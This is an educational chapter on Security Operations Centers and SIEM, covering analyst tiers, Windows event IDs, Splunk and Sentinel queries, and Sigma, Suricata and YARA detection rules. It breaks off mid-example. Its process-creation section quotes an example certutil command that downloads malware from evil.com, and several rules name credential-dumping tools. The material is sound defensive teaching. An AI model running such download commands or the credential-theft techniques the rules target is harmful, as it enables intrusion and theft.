# Chapter 21: Security Operations Center (SOC) & SIEM — The Nerve Center of Defense

> "In security, the question is never 'will we be attacked?' but 'will we detect it in time?'"

---

## Table of Contents
1. Security Operations Center (SOC) Fundamentals
2. SIEM Deep Dive
3. Detection Engineering
4. Alert Triage & Investigation Workflow
5. Endpoint Detection & Response (EDR)
6. Network Detection & Response (NDR)
7. Threat Hunting in the SOC
8. Expert Discussion: Alex & Jordan
9. Top 10 Interview Questions

---

## 1. Security Operations Center (SOC) Fundamentals

### What Is a SOC? People + Process + Technology

A Security Operations Center is the team, the processes, and the technology that monitors, detects, investigates, and responds to cybersecurity incidents 24 hours a day, 7 days a week, 365 days a year. The SOC is where the defense actually happens.

Imagine a hospital emergency room. Patients (security events) arrive constantly. Triage nurses (Tier 1 analysts) rapidly assess each patient and determine severity. Doctors (Tier 2/3 analysts) handle serious cases. Surgeons (incident responders) handle critical cases. Administrators (SOC management) ensure the ER runs efficiently. Medical records (SIEM) track everything. Diagnostic equipment (EDR, NDR, scanners) provides data for decisions.

Without a SOC, security tools generate alerts that nobody investigates, attackers dwell undetected for months, and incidents escalate into catastrophes. With a mature SOC, attacks are detected early, contained quickly, and organizations recover faster with less damage.

**Three pillars of an effective SOC:**

**People:**
- The right analysts with the right skills
- A culture of investigation, not just alert-closing
- Continuous learning and skill development
- Manageable workloads (alert fatigue kills effectiveness)
- Clear escalation paths and communication

**Process:**
- Documented playbooks for every common incident type
- Defined escalation criteria
- SLAs (Service Level Agreements) for response times
- Incident documentation standards
- Post-incident review processes
- Vendor and tool management procedures

**Technology:**
- SIEM: central log aggregation and alerting
- EDR: endpoint visibility and response
- NDR: network traffic analysis
- SOAR: automated response playbooks
- Threat Intelligence Platform (TIP): IOC management
- Ticketing: incident tracking and documentation
- Vulnerability management: knowing your attack surface

### SOC Models: In-House vs. MSSP vs. Hybrid

**In-House SOC:**

The organization builds and staffs its own SOC. Full control over processes, tools, and personnel.

Pros:
- Deep organizational knowledge (analysts know the environment, business context, normal vs. abnormal)
- Direct control over tooling and processes
- Better integration with other IT teams
- No dependency on external vendor
- Proprietary business knowledge stays internal

Cons:
- Expensive: 24/7 coverage requires at minimum 8-10 analysts (3 shifts, 5 days = 15 analyst slots with redundancy)
- Hard to staff: skilled SOC analysts are scarce and expensive ($80-130k in the US)
- Difficult to maintain expertise across all attack types
- Alert fatigue affects in-house teams heavily
- Tool procurement and maintenance responsibility

Best for: Large enterprises, regulated industries (finance, defense, healthcare), organizations with strict data residency requirements

**MSSP (Managed Security Service Provider):**

The organization outsources SOC functions entirely to a third party.

Pros:
- Lower upfront cost
- 24/7 coverage without hiring challenge
- Broad threat intelligence (MSSP sees across hundreds of clients)
- Experienced analysts already trained
- Technology included in the contract

Cons:
- Less organizational context (MSSP analysts don't know your business)
- Alert customization takes time and effort to dial in
- Slower response if escalation requires client approval
- Shared analyst attention across many clients
- Sensitive data leaves your environment (legal/compliance concerns for some sectors)
- Less control over process and tooling

Best for: SMEs, organizations without budget for in-house, organizations needing compliance coverage without security expertise

**Hybrid SOC:**

Combination — typically in-house Tier 1 for fast triage and organizational context, MSSP for 24/7 monitoring overflow and specialized capabilities.

Example structure:
- In-house: 8x5 (business hours) Tier 2 and Tier 3 analysts focusing on complex investigations and threat hunting
- MSSP: 24/7 Tier 1 monitoring with escalation to in-house team for confirmed incidents

### SOC Analyst Tiers — The Career Ladder

```
+================================================================+
|                   SOC TIER STRUCTURE                            |
+================================================================+
|                                                                  |
|  TIER 3: SENIOR ANALYST / THREAT HUNTER                        |
|  +----------------------------------------------------------+   |
|  | Threat hunting (proactive searching for threats)         |   |
|  | Malware reverse engineering                              |   |
|  | Tool development (detection rules, automation)           |   |
|  | Red team support / purple team                           |   |
|  | Mentoring T1/T2 analysts                                 |   |
|  | Architecture review / security engineering               |   |
|  | Advanced incident response                               |   |
|  +---------------------------+------------------------------+   |
|                              | Escalates From               |   |
|  TIER 2: INCIDENT ANALYST   v                               |   |
|  +----------------------------------------------------------+   |
|  | Deep-dive incident investigation                         |   |
|  | Malware triage and initial analysis                      |   |
|  | Forensic analysis (disk, memory, network)                |   |
|  | Containment actions (isolate host, block IP)             |   |
|  | SIEM rule tuning and optimization                        |   |
|  | Communication with stakeholders                          |   |
|  | Escalation to IR team or Tier 3                         |   |
|  +---------------------------+------------------------------+   |
|                              | Escalates From               |   |
|  TIER 1: ANALYST (TRIAGE)   v                               |   |
|  +----------------------------------------------------------+   |
|  | Alert monitoring and initial triage                      |   |
|  | Determine true positive vs. false positive               |   |
|  | Initial data collection (what logs, which systems?)      |   |
|  | Basic playbook execution                                 |   |
|  | Documentation of initial findings                        |   |
|  | Escalation to Tier 2                                    |   |
|  | Closing confirmed false positives                        |   |
|  +----------------------------------------------------------+   |
|                                                                  |
+================================================================+
```

**Tier 1 — Alert Triage Analyst:**
Entry point into SOC work. Primary responsibility: monitor the SIEM alert queue, triage incoming alerts, determine if they're real threats (true positives) or benign activity (false positives). Follow documented playbooks. Escalate confirmed or unclear incidents.

Skills needed: Basic networking, OS fundamentals, log reading, SIEM query language, ticketing systems, communication. Learning period: 6-18 months typically before promotion to Tier 2.

Common mistake for new Tier 1 analysts: closing alerts too quickly without sufficient investigation, or alternatively, escalating everything to Tier 2 without attempting triage.

**Tier 2 — Incident Analyst:**
Handles escalated incidents from Tier 1. Conducts deeper investigation: memory analysis, disk forensics, network packet analysis, malware triage. Responsible for making containment decisions and communicating with affected system owners. Has broader access to security tools and can initiate response actions.

Skills needed: Digital forensics, malware analysis basics, network analysis (Wireshark), scripting (Python), SIEM advanced queries, incident response methodology. Typically 2-5 years of experience.

**Tier 3 — Senior Analyst / Threat Hunter:**
The most experienced analysts. Proactively hunt for threats that elude automated detection. Develop new detection rules and hunting hypotheses. Conduct advanced malware reverse engineering. Support the red team and run purple team exercises. Mentor junior analysts. Often involved in architecture decisions for security tooling.

Skills needed: Advanced forensics, malware RE (IDA Pro, Ghidra), scripting and automation, deep protocol knowledge, ATT&CK expertise, threat intelligence analysis. Typically 5+ years.

### SOC Metrics — Measuring Effectiveness

The most important SOC metrics measure speed and quality of detection and response:

**Mean Time to Detect (MTTD):**
How long from when an attacker first touches your environment until you know about it? Industry benchmark: the M-Trends report shows global median detection time of 16 days. Best-in-class SOCs detect within hours.

```
MTTD = Time of Detection - Time of Initial Compromise
Goal: < 24 hours for critical incidents
Measured by: correlating incident timeline reconstruction with first alert timestamp
```

**Mean Time to Respond (MTTR):**
How long from detection until the threat is contained? This includes investigation, confirmation, containment decisions, and execution of containment actions.

```
MTTR = Time of Containment - Time of Detection
Goal: < 1 hour for critical incidents (host isolation, credential reset)
       < 4 hours for high severity
       < 24 hours for medium severity
```

**Alert Volume and False Positive Rate:**

```
False Positive Rate = (False Positives / Total Alerts) x 100%

Industry problem: many SOCs have >90% false positive rates
This means: analysts spend 90% of their time on non-threats
Impact: alert fatigue, missed real incidents in the noise
Goal: <30% false positive rate (requires aggressive tuning)
```

**Alert Closure Rate / Queue Depth:**
Are analysts keeping up with the alert volume? If the queue is growing faster than it's being drained, you have a capacity problem.

### The Burnout Problem: Alert Fatigue

This is one of the most critical — and underappreciated — challenges in security operations. SOC analyst burnout is epidemic.

Statistics (Tines 2023 Voice of the SOC report):
- 65% of SOC analysts are considering leaving their role
- 71% say alert volumes have increased significantly
- 45% feel their organization doesn't provide adequate tooling
- Average tenure of a Tier 1 SOC analyst: 18 months before burnout or promotion

Why alert fatigue is catastrophic:
- Analysts become desensitized to alerts
- High-severity real alerts get dismissed along with the noise
- Documentation quality degrades
- Investigation depth decreases
- Institutional knowledge walks out the door as analysts leave

Solutions:
1. **SOAR automation:** Automate repetitive Tier 1 triage tasks (IP lookup, hash check, user AD lookup). Reduces alert handling time from 15 minutes to 2 minutes per alert.
2. **Alert tuning:** Aggressively reduce false positives. Track which rules generate most noise, tune or suppress them.
3. **Detection quality over quantity:** 100 high-quality, well-tuned alerts are better than 10,000 noisy low-confidence alerts.
4. **Rotation and specialization:** Don't keep analysts on alert queue for 8 consecutive hours. Rotate between queue work, hunting, tool development.
5. **Meaning and impact:** Show analysts the results of their work. "Your alert on Monday stopped a ransomware attack that would have affected 500 users" creates purpose.

### SOC Tooling Stack

```
+================================================================+
|                    SOC TOOLING ECOSYSTEM                        |
+================================================================+
|                                                                  |
|  DATA COLLECTION                ANALYSIS PLATFORMS              |
|  +------------------+          +---------------------------+    |
|  | EDR Agents       |--------->|                           |    |
|  | Network Taps     |          |   SIEM                    |    |
|  | Firewall Logs    |--------->|   (Splunk / Elastic /     |    |
|  | Web Proxy Logs   |          |    Sentinel / Graylog)    |    |
|  | AD/Identity Logs |--------->|                           |    |
|  | Cloud Audit Logs |          +-------------+-------------+    |
|  | Application Logs |                        |                  |
|  +------------------+                        | Alerts           |
|                                              v                  |
|  THREAT INTELLIGENCE              SOAR PLATFORM                 |
|  +------------------+          +---------------------------+    |
|  | TIP (MISP/       |          | Automated playbooks       |    |
|  |  Recorded Future)|--------->| Case management           |    |
|  | IOC Feeds        |          | Orchestration             |    |
|  | ATT&CK mappings  |          | (Shuffle/TheHive/Palo     |    |
|  +------------------+          |  XSOAR/Cortex)            |    |
|                                +---------------------------+    |
|  RESPONSE CAPABILITIES                                          |
|  +------------------+     +------------------+                 |
|  | EDR Response     |     | Ticketing System |                 |
|  | (Isolate/Kill    |     | (Jira/ServiceNow |                 |
|  |  Process/Delete  |     |  /TheHive)       |                 |
|  +------------------+     +------------------+                 |
+================================================================+
```

---

## 2. SIEM Deep Dive

### What Is SIEM? Security Information and Event Management

SIEM is the central nervous system of a SOC. It collects log data from hundreds or thousands of sources across the organization, normalizes it into a common format, stores it for search and analysis, correlates events across different sources, and generates alerts when suspicious patterns are detected.

**The two letters in SIEM:**
- **SIM (Security Information Management):** Long-term log storage, compliance reporting, forensic analysis. The "historian" function — keeping records of what happened.
- **SEM (Security Event Management):** Real-time correlation, alerting, dashboard monitoring. The "watchdog" function — detecting what's happening now.

**What makes a SIEM work:**

```
+================================================================+
|              SIEM DATA PIPELINE                                 |
+================================================================+
|                                                                  |
| LOG SOURCES                COLLECTION                           |
| +-----------+   Agents/    +------------+                       |
| | Windows   |   Syslog/    | Log        |                       |
| | Servers   |   API  ----->| Collector  |                       |
| +-----------+              | (Logstash/ |                       |
| +-----------+              |  Beats/    |                       |
| | Linux     |   Syslog --->|  Fluentd/  |                       |
| | Servers   |              |  NXLog)    |                       |
| +-----------+              +------+-----+                       |
| +-----------+                     |                             |
| | Firewalls |   Syslog ---------> |                             |
| +-----------+                     | Normalized                  |
| +-----------+                     | Events                      |
| | Cloud     |   API  -----------> |                             |
| | Services  |                     v                             |
| +-----------+              +------------+                       |
|                            | SIEM Core  |                       |
|                            | Indexing & |                       |
|                            | Storage    |                       |
|                            +-----+------+                       |
|                                  |                              |
|                         +--------+---------+                    |
|                         |                  |                    |
|                    +---------+      +----------+               |
|                    | Search  |      | Correla- |               |
|                    | & Query |      | tion     |               |
|                    | Engine  |      | Engine   |               |
|                    +---------+      +-----+----+               |
|                         |                |                      |
|                   Manual            Automated                   |
|                   Investigation     Alerts                      |
|                         |                |                      |
|                         v                v                      |
|                    +----------------------------+               |
|                    | SOC Dashboard              |               |
|                    | Alert Queue                |               |
|                    | Dashboards & Reports       |               |
|                    +----------------------------+               |
+================================================================+
```

### Critical Windows Event IDs Every SOC Analyst Must Know

Windows generates thousands of event types. These are the most critical for security monitoring:

**Authentication Events:**

```
Event ID 4624 -- Successful Logon
  Critical fields: LogonType, TargetUserName, WorkstationName, IpAddress
  LogonType values:
    2  = Interactive (local console logon)
    3  = Network (file shares, scheduled tasks using network creds)
    4  = Batch (scheduled tasks)
    5  = Service (service startup)
    7  = Unlock (workstation unlock)
    8  = NetworkCleartext (plaintext password over network - OLD)
    9  = NewCredentials (runas with /netonly)
    10 = RemoteInteractive (RDP login) *** monitor this closely ***
    11 = CachedInteractive (offline/cached credentials)
  
  Why it matters:
  - Logon Type 10 (RDP) from unusual source = lateral movement
  - Logon Type 3 from attacker tool = Pass-the-Hash
  - Many 4624 from same IP across different users = password spray

Event ID 4625 -- Failed Logon
  Failed logons are normal -- everyone miskeys passwords
  BUT patterns of failures = attack:
  - Many 4625 from same source to same account = brute force
  - Many 4625 from same source to many accounts = password spray
  - Failure with SubStatus 0xC000006A = wrong password (account exists)
  - Failure with SubStatus 0xC0000064 = username doesn't exist

Event ID 4648 -- Logon Using Explicit Credentials
  Triggered when runas, WMI, or Pass-the-Hash tools are used
  "A logon was attempted using explicit credentials"
  Common in lateral movement: attacker passes credentials to access remote system
  
Event ID 4672 -- Special Privileges Assigned
  Fired every time an admin logs in (special privileges = admin rights)
  Alert on: privileged logon from unusual workstation/time
  "An administrator just logged in from a developer workstation at 2 AM"
```

**Process Events:**

```
Event ID 4688 -- Process Creation (A New Process Has Been Created)
  This is a gold mine for detecting attacks
  Critical fields: NewProcessName, CommandLine, ParentProcessName
  
  Why CommandLine matters:
  Normal: C:\Windows\System32\notepad.exe
  Attack: powershell.exe -enc JABjAGwAaQBlAG4AdA... (encoded command)
  Attack: cmd.exe /c certutil -urlcache -f http://evil.com/malware.exe C:\mal.exe
  Attack: wscript.exe C:\Users\Public\payload.js
  
  Key detections:
  - powershell.exe with -enc/-encodedcommand flag
  - PowerShell downloading from internet (Net.WebClient.DownloadString)
  - cmd.exe spawned by Office applications (Word spawning cmd = macro malware)
  - Unusual parent-child process relationships
  - Binaries running from temp/public/appdata directories
  - certutil.exe downloading files (abuse of legitimate tool)
  
  IMPORTANT: Must enable "Process Command Line Auditing" in GPO
  without this, 4688 only shows process name, not command line arguments
```

**Persistence Events:**

```
Event ID 4698 -- Scheduled Task Created
Event ID 4700 -- Scheduled Task Enabled
Event ID 4702 -- Scheduled Task Updated
  Attackers create scheduled tasks for persistence
  Red flags:
  - Task created by unusual user
  - Task running unusual binary (from temp/public directory)
  - Task running encoded PowerShell
  - Task running at boot or at logon
  
Event ID 7045 -- Service Installed in the System
  Attackers install malicious services for persistence
  Red flags:
  - Service binary in unusual location
  - Service name mimicking legitimate services (with typos)
  - Service installed outside of normal maintenance windows
  - Service binary with no digital signature
```

**Account Management Events:**

```
Event ID 4720 -- User Account Created
  Alert on any user account created outside of normal IT processes
  Attackers create backdoor accounts for persistence
  
Event ID 4732 -- Member Added to Security-Enabled Local Group
Event ID 4728 -- Member Added to Security-Enabled Global Group
  Attackers add themselves to admin groups for privilege escalation
  Critical: alert on any addition to "Domain Admins", "Administrators",
  "Remote Desktop Users", "Enterprise Admins"
```

**Other Critical Events:**

```
Event ID 4663 -- Object Access Attempted
  Monitors access to sensitive files/folders (if Object Access Auditing enabled)
  Use for: detecting access to HR files, finance data, source code
  
Event ID 1102 -- Audit Log Cleared
  An attacker cleared the Security event log
  This should be an immediate critical alert -- legitimate admins rarely clear logs
  
Event ID 4947 -- Windows Firewall Rule Modified
  Attacker modifying firewall to allow their backdoor traffic
```

### Linux Log Sources

```
/var/log/auth.log (or /var/log/secure on RHEL):
  All authentication events
  sudo usage, SSH logins, PAM authentication
  Hunt: multiple failed SSH logins, sudo -i to root, unusual user logins

/var/log/syslog (or /var/log/messages):
  General system messages
  Service starts/stops, kernel messages, cron job execution

auditd logs (/var/log/audit/audit.log):
  Kernel-level audit trail
  Configured via /etc/audit/rules.d/
  Can capture: file access, network connections, process execution, privilege use
  Example rules:
  -a always,exit -F arch=b64 -S execve -k process_execution
  -w /etc/passwd -p wa -k credential_change
  -w /etc/shadow -p wa -k credential_change

/var/log/cron: Cron job execution (persistence via cron)
/var/log/apache2/access.log: Web server access
/var/log/mysql/mysql.log: Database queries
```

### SIEM Platforms Comparison

**Elastic SIEM (ELK Stack) — Open Source Powerhouse**

The ELK stack (Elasticsearch, Logstash, Kibana) is the most popular open-source logging and SIEM platform. "Beats" (Filebeat, Winlogbeat, Packetbeat) are lightweight agents for log collection.

```
Component      Function
-------------------------------------------------------------
Elasticsearch  Search and analytics engine, stores all logs
Logstash       Log ingestion pipeline -- parse, filter, transform
Kibana         Web UI -- dashboards, Discover, Alerts, SIEM
Filebeat       Lightweight log shipper for Linux files
Winlogbeat     Windows Event Log shipper
Packetbeat     Network packet data shipper
Metricbeat     System and service metrics

Cost model:
- Basic (free): search, dashboards, Kibana SIEM
- Platinum (paid): ML anomaly detection, role-based access control
- Enterprise (paid): advanced features

Strengths:
- Free tier is genuinely powerful
- Extremely scalable (handles petabytes)
- Active community and ecosystem
- Great for cloud environments
- Elastic Common Schema (ECS) standardizes field names across all sources

Weaknesses:
- Complex to set up and maintain
- Requires significant infrastructure expertise
- Elasticsearch cluster management is non-trivial
- ML features require paid tier
```

**Splunk — The Enterprise Standard**

Splunk is the most widely deployed enterprise SIEM. It uses its own query language (SPL — Search Processing Language) and has the largest ecosystem of integrations and apps.

```
Key Splunk concepts:
- Indexers: store and index data
- Search Heads: receive queries, return results
- Heavy/Universal Forwarders: collect and ship logs
- SPL: Splunk's powerful query/analytics language

SPL query examples:
# Failed logons from a specific IP:
index=windows EventCode=4625 src_ip=185.220.101.45
| stats count by user, src_ip, dest

# Top talkers by bytes:
index=network | stats sum(bytes) as total_bytes by src_ip
| sort -total_bytes | head 20

# PowerShell with encoded commands:
index=windows EventCode=4688 
| where like(CommandLine, "%-enc%") OR like(CommandLine, "%-encodedcommand%")
| stats count by Computer, User, CommandLine

# Correlate failed then successful logon (brute force success):
index=windows EventCode=4625 
| transaction user maxspan=30m maxevents=50
| where eventcount > 5
| join user [search index=windows EventCode=4624]

Cost:
- Pricing based on daily data ingestion volume
- Extremely expensive at scale ($50-100k+/year for large deployments)
- Free tier: 500MB/day (barely usable for real monitoring)

Strengths:
- Industry standard -- huge community, thousands of apps
- Powerful SPL for complex analytics
- Enterprise features (RBAC, clustering, clustering)
- Excellent professional services ecosystem
- Best dashboard and reporting capabilities

Weaknesses:
- Very expensive
- SPL has a learning curve
- Requires significant Splunk expertise to maintain
- Vendor lock-in
```

**Microsoft Sentinel — Cloud-Native SIEM**

Sentinel is Microsoft's cloud-native SIEM built on Azure Monitor / Log Analytics. It uses KQL (Kusto Query Language) for queries and has deep integration with Microsoft 365 and Azure services.

```
Sentinel strengths:
- Native integration: Azure AD, Office 365, Defender suite
- Pay-per-GB pricing (more predictable than Splunk)
- 90-day free data retention for Microsoft data sources
- Built-in AI: Fusion ML for alert correlation
- SOAR built-in (Logic Apps based playbooks)
- No infrastructure to manage (fully managed service)

KQL query examples:
// Failed sign-ins then successful (suspicious):
SigninLogs
| where ResultType != "0"
| summarize FailedAttempts = count() by UserPrincipalName, IPAddress
| where FailedAttempts > 10
| join kind=inner (
    SigninLogs | where ResultType == "0"
) on UserPrincipalName

// Anomalous process creation:
SecurityEvent
| where EventID == 4688
| where CommandLine has_any ("powershell", "cmd", "wscript")
    and ParentProcessName has_any ("winword.exe", "excel.exe", "outlook.exe")
| project TimeGenerated, Computer, Account, ParentProcessName, 
          NewProcessName, CommandLine

Weaknesses:
- Azure-centric (best value for Microsoft shops)
- KQL is powerful but different learning curve
- Data ingestion costs can surprise (check what you're ingesting)
- Less flexible for on-premises only environments
```

**Graylog — Open Source, Easier Than ELK:**

```
Graylog is open source (with commercial enterprise option)
Uses Elasticsearch under the hood but simpler UI and management
Better suited for organizations that want open source but find ELK too complex

Strengths:
- Easier to set up than full ELK
- Good web UI for log search
- Stream-based routing (route logs to different buckets)
- Alert pipelines built in

Weaknesses:
- Less ecosystem than Splunk or Elastic
- Community smaller
- Enterprise features require paid version
```

---

## 3. Detection Engineering

### Writing Detection Rules — The Heart of SOC Work

Detection engineering is the discipline of systematically building, testing, maintaining, and improving the detection rules that make a SOC effective. If the SIEM is a telescope, detection rules are the lens configuration — they determine what you can actually see.

Detection engineers must balance three competing demands:
1. **Coverage:** Catch as many real attacks as possible (high true positive rate)
2. **Precision:** Don't flag benign activity (low false positive rate)
3. **Latency:** Detect quickly (real-time rather than hours later)

These three are in tension. Highly specific rules catch specific attacks (low FP, low coverage). Broad behavioral rules catch many attacks (high coverage, high FP). Good detection engineering finds the right balance.

### Sigma Rules — The Universal Detection Format

Sigma is a generic detection rule format that can be converted to any SIEM query language. This solves a major problem: you write a detection rule once in Sigma, and convert it to Splunk SPL, Elastic KQL, Microsoft Sentinel KQL, ArcSight, QRadar, or any other SIEM automatically using the sigmac or pySigma converter.

**Sigma Rule Structure:**

```yaml
title: Mimikatz LSASS Access Detection
status: stable
description: |
  Detects Mimikatz credential dumping by monitoring for
  processes accessing LSASS memory with suspicious access rights.
  Mimikatz requires PROCESS_VM_READ access (0x10) to read LSASS memory.
  
references:
  - https://attack.mitre.org/techniques/T1003/001/
  - https://github.com/gentilkiwi/mimikatz

author: Detection Engineering Team
date: 2024/01/15
modified: 2024/06/01

tags:
  - attack.credential_access
  - attack.t1003.001
  - car.2019-04-004

logsource:
  category: process_access        # Sysmon Event ID 10
  product: windows

detection:
  selection:
    TargetImage|endswith: '\lsass.exe'
    GrantedAccess|contains:
      - '0x1010'    # PROCESS_VM_READ | PROCESS_QUERY_INFORMATION
      - '0x1038'    # PROCESS_VM_READ | PROCESS_VM_WRITE | ...
      - '0x143a'    # Common Mimikatz GrantedAccess pattern
      - '0x40'      # PROCESS_DUP_HANDLE
      - '0x1400'    # PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED
  
  filter_main_antivirus:
    SourceImage|contains:
      - 'MsMpEng.exe'       # Windows Defender
      - 'MsSense.exe'       # Microsoft Defender for Endpoint
      - 'CrowdStrike'       # CrowdStrike Falcon
      - 'SentinelOne'       # SentinelOne agent
  
  condition: selection and not filter_main_antivirus

fields:
  - SourceImage
  - TargetImage
  - GrantedAccess

falsepositives:
  - Legitimate security tools performing security checks
  - Anti-cheat software in gaming systems
  
level: high
```

**Converting Sigma to SIEM queries:**

```bash
# Install sigma tools:
pip install sigmatools pySigma

# Convert to Splunk:
sigmac -t splunk rules/mimikatz_lsass.yml
# Output: (index=windows EventID=10) TargetImage="*\lsass.exe" GrantedAccess IN ("0x1010","0x1038","0x143a")

# Convert to Elastic:
sigmac -t es-qs rules/mimikatz_lsass.yml

# Convert to Microsoft Sentinel (KQL):
sigmac -t azure-monitor rules/mimikatz_lsass.yml

# Bulk convert entire rules directory:
sigmac -t splunk -r rules/ -o output/
```

**The power of Sigma ecosystem:**
- SigmaHQ on GitHub: thousands of community-maintained rules
- Updated for new CVEs and attack techniques
- Mapped to MITRE ATT&CK
- Free and open source

### Snort/Suricata Rules — Network Detection

Suricata is the modern open-source intrusion detection/prevention system (IDS/IPS). It analyzes network traffic in real-time and matches against rules.

```
Suricata rule structure:
action  protocol  src_ip   src_port  direction  dst_ip   dst_port  (options)

Examples:

# Detect Mimikatz SMB traffic (Pass-the-Hash):
alert smb any any -> $HOME_NET any (
  msg:"CREDENTIAL DUMPING Possible Mimikatz PtH Activity";
  content:"|57 00 69 00 6E 00 74 00 65 00 72 00 6E 00 61 00 6C 00|";
  classtype:credential-theft;
  sid:1000001;
  rev:1;
)

# Detect Cobalt Strike default SSL certificate:
alert tls any any -> any any (
  msg:"C2 Cobalt Strike Default Certificate";
  tls.cert_subject; content:"CN=Major Cobalt Strike";
  classtype:trojan-activity;
  sid:1000002;
  rev:1;
)

# Detect DNS tunneling (high-entropy subdomains):
alert dns any any -> any 53 (
  msg:"EXFIL Possible DNS Tunneling High Entropy Subdomain";
  dns.query;
  byte_test:1,>,50,0,relative;  # Subdomain length > 50 chars
  threshold: type limit, track by_src, count 5, seconds 60;
  classtype:data-loss;
  sid:1000003;
  rev:1;
)

# Detect WannaCry/EternalBlue:
alert smb any any -> any 445 (
  msg:"EXPLOIT EternalBlue SMB MS17-010 Attempt";
  flow:to_server,established;
  content:"|00 00 00 31 ff|SMB";
  depth:9;
  content:"|62 00|";
  distance:56;
  within:4;
  classtype:attempted-admin;
  sid:1000004;
  rev:1;
)
```

**ET (Emerging Threats) Rules:**
Proofpoint's Emerging Threats project provides thousands of Suricata/Snort rules updated daily. The open ruleset is free; the pro ruleset (faster updates, more rules) is commercial.

```bash
# Install ET Open Rules:
suricata-update add-source et/open
suricata-update run

# Install ET Pro (commercial):
suricata-update add-source et/pro --url https://rules.emergingthreats.net/...

# Update daily via cron:
0 2 * * * /usr/bin/suricata-update run && systemctl restart suricata
```

### YARA Rules — File and Memory Pattern Matching

YARA is the pattern matching tool for malware researchers. YARA rules describe patterns — byte sequences, strings, and conditions — that identify malware families.

```
YARA rule example (detecting Mimikatz):
rule Mimikatz_Binary
{
    meta:
        description = "Detects Mimikatz credential dumping tool"
        author = "Detection Engineering"
        date = "2024-01-15"
        hash1 = "fc525c9683e8fe067095ba2ddc971889"
        reference = "https://attack.mitre.org/techniques/T1003/001/"
    
    strings:
        $str1 = "mimikatz" nocase
        $str2 = "sekurlsa::logonpasswords" nocase
        $str3 = "lsadump::sam" nocase
        $str4 = "kerberos::golden" nocase
        $str5 = { 6D 69 6D 69 6B 61 74 7A 00 }  // hex pattern "mimikatz\0"
        
        // Mimikatz copyright string:
        $copyright = "Benjamin DELPY" nocase
        
    condition:
        uint16(0) == 0x5A4D and  // MZ header (PE file)
        filesize < 10MB and
        (2 of ($str*) or $copyright)
}
```

YARA is used in:
- EDR solutions (scan files on disk and in memory)
- Malware sandbox analysis
- SIEM integration (scan files uploaded/created)
- Incident response (scan compromised hosts)

### Detection Categories and the Tradeoff

```
+================================================================+
|              DETECTION CATEGORY TRADEOFFS                       |
+================================================================+
|                                                                  |
|  DETECTION TYPE   | NOISE  | COVERAGE | EVASIBILITY             |
|                   |        |          |                          |
|  IOC-based        |  LOW   |  LOW     |  EASY to evade          |
|  (Known-bad hash, |        |          |  (rotate infrastructure) |
|   IP, domain)     |        |          |                          |
|                   |        |          |                          |
|  Signature-based  |  LOW   |  MEDIUM  |  MEDIUM to evade        |
|  (YARA/Snort rule |        |          |  (modify binary,        |
|   matching known  |        |          |   encrypt traffic)       |
|   patterns)       |        |          |                          |
|                   |        |          |                          |
|  Behavioral/TTP   |  MEDIUM|  HIGH    |  HARD to evade          |
|  (ATT&CK technique|        |          |  (changing technique    |
|   detection)      |        |          |   requires different    |
|                   |        |          |   skills/tools)         |
|                   |        |          |                          |
|  Anomaly-based    |  HIGH  |  HIGHEST |  VERY HARD to evade     |
|  (Statistical     |        |          |  (must blend with       |
|   deviation from  |        |          |   baseline perfectly)   |
|   baseline)       |        |          |                          |
+================================================================+
```

**Best practice:** Layer all four types. IOC matching for quick wins on commodity threats. Behavioral for APT-level threats. Anomaly as a safety net.

### Testing Detection Rules: The Validation Workflow

A detection rule that hasn't been tested is just a hypothesis. Before deploying to production:

```
Detection Rule Testing Workflow:

1. WRITE RULE
   Write Sigma rule or native SIEM rule for specific technique

2. GENERATE TEST DATA
   Use Atomic Red Team to execute the specific ATT&CK technique:
   Invoke-AtomicTest T1003.001  # Execute LSASS dump

3. VERIFY DETECTION
   Check SIEM: did the rule fire?
   If YES: rule works. Check the alert quality.
   If NO: debug -- is the log source sending data? Is field mapping correct?

4. CHECK FALSE POSITIVES
   Run for 1 week in alert mode (not blocking) in staging
   Count false positives. If >5 per day, tune the rule.
   Common tuning: add exclusions for known-good processes

5. DOCUMENT AND DEPLOY
   Document: what the rule detects, expected behavior, known FPs, tuning done
   Deploy to production with monitoring
   
6. VALIDATE IN PRODUCTION
   Re-run Atomic Red Team test in production (controlled)
   Confirm the rule still fires
   This validates the entire pipeline (log collection -> SIEM -> alert)
```

---

## 4. Alert Triage & Investigation Workflow

### Initial Alert Triage: True Positive or False Positive?

When an alert arrives in the SIEM queue, the Tier 1 analyst must answer one question quickly: is this real?

**The 5W1H Framework for Alert Triage:**

```
WHAT:   What happened? (Mimikatz detected? PowerShell encoding? Failed logins?)
WHO:    Which user? Which system? (user@company.com on DESKTOP-XYZ123)
WHEN:   When did this happen? (Business hours? Middle of night? Weekend?)
WHERE:  Which network segment? (Internet-facing? Internal? DMZ? Finance VLAN?)
WHY:    Why might this have happened? (Legitimate pentester? IT admin? Attacker?)
HOW:    What technique was used? (ATT&CK mapping?)
```

**Triage decision tree:**

```
Alert arrives
     |
     v
Is this a known false positive pattern?
(e.g., IT admin always runs this script on Tuesdays)
     |
   YES: Close as FP, document, consider tuning
     |
    NO:
     v
Is there context that explains this?
(e.g., Change management ticket for this activity today)
     |
   YES: Verify with change owner, close as expected
     |
    NO:
     v
Is the user/system known for this behavior?
(e.g., Developer's laptop triggering PowerShell alert)
     |
   YES: Gather more evidence. Is this their normal dev work?
     |
    NO:
     v
Escalate to Tier 2 for deep investigation
```

### Alert Enrichment

Before escalating or closing, enrich the alert with additional context:

**IP Address enrichment:**
- Geolocation: Is this IP in a country we operate in? If a US company sees admin login from Russia, that's suspicious.
- Reputation: VirusTotal, Shodan, AbuseIPDB — is this IP known malicious?
- Reverse DNS: What hostname resolves to this IP? (VPN provider? Tor exit node? Residential ISP?)
- Passive DNS history: what domains have pointed to this IP?

**File hash enrichment:**
- VirusTotal: how many AV engines detect this file as malicious?
- Sandbox analysis: detonate the file in a sandbox (Cuckoo, AnyRun, Hybrid Analysis) to see what it does
- YARA rules: does this file match any known malware family?

**User enrichment:**
- Active Directory: what is this user's role, department, location?
- Recent activity: is this unusual for this user? (user normally logs in from California; alert is from Germany)
- HR data: is this user on a performance plan, leaving the company, or recently terminated?

**Automated enrichment with SOAR:**

```python
# Example SOAR playbook (pseudo-code):
def alert_triage_playbook(alert):
    # Step 1: Extract IOCs from alert
    ip = alert.get('src_ip')
    hash = alert.get('file_hash')
    user = alert.get('username')
    
    # Step 2: Parallel enrichment
    ip_reputation = virustotal.check_ip(ip)
    ip_geo = maxmind.geolocate(ip)
    hash_analysis = virustotal.check_hash(hash)
    user_info = active_directory.get_user(user)
